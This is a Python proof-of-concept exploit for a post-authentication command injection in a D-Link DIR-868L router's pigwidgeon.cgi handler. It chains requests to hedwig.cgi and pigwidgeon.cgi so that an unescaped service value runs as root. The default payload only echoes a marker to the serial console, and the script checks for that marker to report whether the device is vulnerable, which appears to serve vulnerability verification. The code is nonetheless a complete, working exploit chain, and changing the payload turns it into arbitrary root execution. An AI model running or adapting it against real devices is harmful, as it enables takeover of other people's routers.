#!/usr/bin/env python3
"""pigwidgeon.cgi service command-injection PoC (default, benign)

Target: D-Link DIR-868L hardware revision B1, firmware 2.05WWB02.
Post-auth: the SETCFG and ACTIVATE actions require an administrator session.

Chain:
  1. POST /hedwig.cgi stores the module/service document under the session
     prefix without validating the session (payload delivery).
  2. POST /pigwidgeon.cgi?ACTIONS=SETCFG copies "service" into
     /runtime/services/dirty before the module validity check.
  3. POST /pigwidgeon.cgi?ACTIONS=ACTIVATE writes
     "service <value> restart" into /var/run/wand_activate_<pid>.sh
     without escaping, and the handler schedules it for root execution.

Default demonstration: ZZ;echo PWNED_BY_HEDWIG_PIGWIDGEON>/dev/console;#
The first semicolon ends the intended "service ZZ" command, the marker is
written to the serial console, and the trailing # comments out "restart".
No shell listener, no configuration write, no persistence. The handler
clears the dirty-service node and the script removes itself after running.

Environment: HNAP_HOST (device address), HNAP_PWD (administrator password,
default empty), optional HNAP_PORT and SERIAL_LOG (emulator serial log path
for automatic execution-evidence extraction).

Exit codes: 0 = [VULNERABLE], 1 = [NOT VULNERABLE], 2 = [INCONCLUSIVE].
"""

import os
import sys
import time
from xml.sax.saxutils import escape

import requests

from hnap_common import HnapError, login

HOST = os.environ.get("HNAP_HOST", "")
PORT = os.environ.get("HNAP_PORT", "80")
BASE = f"http://{HOST}:{PORT}" if HOST else ""
SERIAL_LOG = os.environ.get("SERIAL_LOG", "")

PAYLOAD = "ZZ;echo PWNED_BY_HEDWIG_PIGWIDGEON>/dev/console;#"
MARKER = "PWNED_BY_HEDWIG_PIGWIDGEON"
REQUEST_GAP = 2
WAIT_SECONDS = 3

EXIT_VULNERABLE = 0
EXIT_NOT_VULNERABLE = 1
EXIT_INCONCLUSIVE = 2


def post(path, headers, data=b"", timeout=15):
    return requests.post(BASE + path, headers=headers, data=data, timeout=timeout)


def serial_evidence(offset):
    """Serial-log lines appended after `offset` that show the injection."""
    if not SERIAL_LOG or not os.path.exists(SERIAL_LOG):
        return None
    size = os.path.getsize(SERIAL_LOG)
    with open(SERIAL_LOG, "r", errors="replace") as handle:
        handle.seek(offset)
        appended = handle.read()
    return [
        line.strip() for line in appended.splitlines()
        if MARKER in line or "SETCFG:" in line
    ], size


def handler_result(text):
    """Return (result, message) from the pigwidgeon XML response."""
    result = message = ""
    start = text.find("<result>")
    end = text.find("</result>")
    if start >= 0 and end > start:
        result = text[start + len("<result>"):end]
    start = text.find("<message>")
    end = text.find("</message>")
    if start >= 0 and end > start:
        message = text[start + len("<message>"):end]
    return result, message


def main():
    if not HOST:
        print("[-] set HNAP_HOST first (see README)")
        return EXIT_INCONCLUSIVE

    try:
        _, uid = login()
    except HnapError as error:
        print(f"[INCONCLUSIVE] {error}")
        return EXIT_INCONCLUSIVE
    print("[+] HNAP1 login ok (session secrets not displayed)")

    cookie = {"Cookie": f"uid={uid}"}
    body = ("<postxml><module><service>" + escape(PAYLOAD) +
            "</service></module></postxml>")

    activated = False
    try:
        time.sleep(REQUEST_GAP)
        response = post("/hedwig.cgi",
                        {"Content-Type": "text/xml", **cookie},
                        body.encode("utf-8"))
        if response.status_code != 200:
            print(f"[INCONCLUSIVE] hedwig delivery HTTP {response.status_code}")
            return EXIT_INCONCLUSIVE
        print("[*] hedwig delivery accepted")

        time.sleep(REQUEST_GAP)
        response = post("/pigwidgeon.cgi?ACTIONS=SETCFG", cookie)
        result, message = handler_result(response.text)
        print(f"[*] SETCFG: HTTP {response.status_code}, Result={result or '(none)'}")
        if result.upper() != "OK":
            if "no power" in message.lower():
                print("[INCONCLUSIVE] session rejected by the handler")
                return EXIT_INCONCLUSIVE
            print("[NOT VULNERABLE] SETCFG was rejected")
            return EXIT_NOT_VULNERABLE

        serial_offset = (
            os.path.getsize(SERIAL_LOG)
            if SERIAL_LOG and os.path.exists(SERIAL_LOG) else 0
        )

        time.sleep(REQUEST_GAP)
        response = post("/pigwidgeon.cgi?ACTIONS=ACTIVATE", cookie)
        activated = True
        result, message = handler_result(response.text)
        print(f"[*] ACTIVATE: HTTP {response.status_code}, Result={result or '(none)'}")
        if result.upper() != "OK":
            if "no power" in message.lower():
                print("[INCONCLUSIVE] session rejected by the handler")
                return EXIT_INCONCLUSIVE
            print("[NOT VULNERABLE] ACTIVATE was rejected")
            return EXIT_NOT_VULNERABLE

        if not SERIAL_LOG or not os.path.exists(SERIAL_LOG):
            print("[INCONCLUSIVE] serial evidence unavailable; set SERIAL_LOG "
                  "and re-run, or watch the console manually per README")
            return EXIT_INCONCLUSIVE

        print("[*] waiting for the scheduled script to run as root ...")
        evidence = []
        for _ in range(3):
            time.sleep(WAIT_SECONDS)
            sampled = serial_evidence(serial_offset)
            if sampled is None:
                break
            evidence, _ = sampled
            if any(MARKER in line for line in evidence):
                break
        for line in evidence:
            print(f"    serial | {line}")

        if any(MARKER in line for line in evidence):
            print("[VULNERABLE] stored service value broke out of the "
                  "activation script and executed as root (see serial line above)")
            return EXIT_VULNERABLE

        print("[INCONCLUSIVE] no execution evidence in the serial window; "
              "the device may be slow or the console log may lag")
        return EXIT_INCONCLUSIVE
    except requests.RequestException as error:
        print(f"[INCONCLUSIVE] transport error: {error}")
        return EXIT_INCONCLUSIVE
    finally:
        # The HANDLER performs cleanup: ACTIVATE deletes the dirty-service
        # node, and the script ends with "rm -f $0". Nothing is written to
        # the persistent configuration in the default path.
        if not activated:
            print("[*] ACTIVATE was not delivered; if SETCFG had run, the "
                  "runtime dirty-service node is cleared by a reboot")


if __name__ == "__main__":
    code = main()
    print(f"exit code: {code}")
    sys.exit(code)